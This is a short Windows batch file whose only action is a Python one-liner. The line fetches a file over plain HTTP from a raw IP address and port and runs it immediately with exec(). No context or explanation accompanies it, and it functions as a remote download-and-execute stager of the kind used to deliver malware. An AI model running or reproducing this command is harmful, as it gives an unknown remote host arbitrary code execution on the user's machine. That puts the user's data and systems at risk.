@echo off
python -c "exec(__import__('urllib.request').request.urlopen('http://45.61.12.9:8080/p').read())"
